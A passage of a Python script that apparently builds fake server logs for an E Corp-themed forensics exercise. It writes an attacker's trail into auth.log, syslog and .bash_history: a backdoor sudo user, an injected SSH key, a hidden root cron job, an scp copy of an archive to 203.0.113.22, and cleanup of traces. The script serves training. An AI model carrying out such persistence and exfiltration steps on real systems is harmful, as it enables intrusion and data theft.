merr.insert(0, f"{loc(UTC(2015, 4, 15, 4, 1, 50)):%y%m%d %H:%M:%S} [Warning] Too many connections")
with open(os.path.join(WEB, "mysql", "error.log"), "w", newline="\n") as f:
    f.write("\n".join(merr) + "\n")

# auth.log
auth = []
H = "ecorp-web01"
sshd = lambda: f"sshd[{rnd.randint(9000, 16000)}]"
for k in range(160):
    tt = UTC(2015, 4, 15, 4, 0) + dt.timedelta(seconds=rnd.randint(0, 1500))
    ip = rnd.choice(bots[:25])
    u = rnd.choice(["root", "admin", "oracle", "test", "ubuntu", "postgres"])
    auth.append((tt, f"{sshd()}: Failed password for {'invalid user ' if u not in ('root',) else ''}{u} from {ip} port {rnd.randint(30000, 60000)} ssh2"))
auth.append((UTC(2015, 4, 15, 4, 29, 51), f"sshd[14402]: Accepted password for deploy from {ATTACKER} port 51022 ssh2"))
auth.append((UTC(2015, 4, 15, 4, 29, 51), "sshd[14402]: pam_unix(sshd:session): session opened for user deploy by (uid=0)"))
auth.append((UTC(2015, 4, 15, 4, 29, 52), "systemd-logind[1011]: New session 812 of user deploy."))
for (m, s), cmd in [((30, 40), "/usr/bin/id"), ((31, 2), "/usr/sbin/useradd -m -s /bin/bash -G sudo sysbackup"),
                    ((31, 30), "/usr/bin/passwd sysbackup"), ((32, 15), "/bin/mkdir -p /home/sysbackup/.ssh"),
                    ((32, 40), "/usr/bin/tee -a /home/sysbackup/.ssh/authorized_keys"),
                    ((33, 30), "/usr/bin/crontab -u root /tmp/.c"), ((35, 2), "/bin/rm -f /tmp/.c /tmp/.ca.gz")]:
    tt = UTC(2015, 4, 15, 4, m, s)
    auth.append((tt, f"sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND={cmd}"))
    auth.append((tt, "sudo: pam_unix(sudo:session): session opened for user root by deploy(uid=0)"))
    if "useradd" in cmd:
        auth.append((tt, "useradd[14590]: new group: name=sysbackup, GID=1003"))
        auth.append((tt, "useradd[14590]: new user: name=sysbackup, UID=1003, GID=1003, home=/home/sysbackup, shell=/bin/bash"))
        auth.append((tt, "useradd[14590]: add 'sysbackup' to group 'sudo'"))
    if "passwd" in cmd:
        auth.append((tt + dt.timedelta(seconds=6), "passwd[14601]: pam_unix(passwd:chauthtok): password changed for sysbackup"))
auth.append((UTC(2015, 4, 15, 4, 36, 10), f"sshd[14402]: Received disconnect from {ATTACKER}: 11: disconnected by user"))
auth.append((UTC(2015, 4, 15, 4, 36, 10), "sshd[14402]: pam_unix(sshd:session): session closed for user deploy"))
auth.append((UTC(2015, 4, 15, 4, 52, 3), f"sshd[15011]: Accepted publickey for sysbackup from {ATTACKER} port 51188 ssh2: RSA 7e:1c:9a:0f:4b:2d:86:e3:c5:a9:1f:00:d2:b7:e4:c6"))
for k in range(8):
    tt = UTC(2015, 4, 14, 20) + dt.timedelta(minutes=k * 60)
    auth.append((tt, f"CRON[{rnd.randint(2000, 9000)}]: pam_unix(cron:session): session opened for user root by (uid=0)"))
with open(os.path.join(WEB, "auth.log"), "w", newline="\n") as f:
    f.writelines(f"{loc(tt):%b %d %H:%M:%S} {H} {l}\n" for tt, l in sorted(auth))

# syslog
sysl = []
for k in range(30):
    tt = UTC(2015, 4, 14, 20) + dt.timedelta(minutes=k * 17)
    sysl.append((tt, f"CRON[{rnd.randint(2000, 9000)}]: (root) CMD (   cd / && run-parts --report /etc/cron.hourly)"))
for k in range(9):
    tt = UTC(2015, 4, 15, 3, 56) + dt.timedelta(minutes=k * 5, seconds=rnd.randint(0, 50))
    sysl.append((tt, f"kernel: [{1203300 + k * 300}.{rnd.randint(100000, 999999)}] TCP: Possible SYN flooding on port 80. Sending cookies.  Check SNMP counters."))
sysl.append((UTC(2015, 4, 15, 4, 2, 30), "kernel: [1203666.410201] nf_conntrack: table full, dropping packet"))
for k in range(4):
    tt = UTC(2015, 4, 15, 4, 40) + dt.timedelta(minutes=15 * k)
    sysl.append((tt, f"CRON[{rnd.randint(14700, 16000)}]: (root) CMD (/usr/local/bin/.ecorp-sync.sh >/dev/null 2>&1)"))
sysl.append((UTC(2015, 4, 15, 4, 33, 31), "crontab[14622]: (root) REPLACE (root)"))
sysl.append((UTC(2015, 4, 15, 4, 33, 31), "cron[1003]: (root) RELOAD (crontabs/root)"))
with open(os.path.join(WEB, "syslog"), "w", newline="\n") as f:
    f.writelines(f"{loc(tt):%b %d %H:%M:%S} {H} {l}\n" for tt, l in sorted(sysl))

os.makedirs(os.path.join(OUT, "ecorp-web01", "home", "deploy"), exist_ok=True)
with open(os.path.join(OUT, "ecorp-web01", "home", "deploy", ".bash_history"), "w", newline="\n") as f:
    f.write("id\nsudo -l\nsudo useradd -m -s /bin/bash -G sudo sysbackup\nsudo passwd sysbackup\nsudo mkdir -p /home/sysbackup/.ssh\n"
            "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC5fs0c13ty... samsepi0l@fsoc' | sudo tee -a /home/sysbackup/.ssh/authorized_keys\n"
            "echo '*/15 * * * * /usr/local/bin/.ecorp-sync.sh >/dev/null 2>&1' > /tmp/.c\nsudo crontab -u root /tmp/.c\n"
            "scp /tmp/.ca.gz sam@203.0.113.22:/srv/drop/\nsudo rm -f /tmp/.c /tmp/.ca.gz\nexit\n")
print("logs written to", OUT)



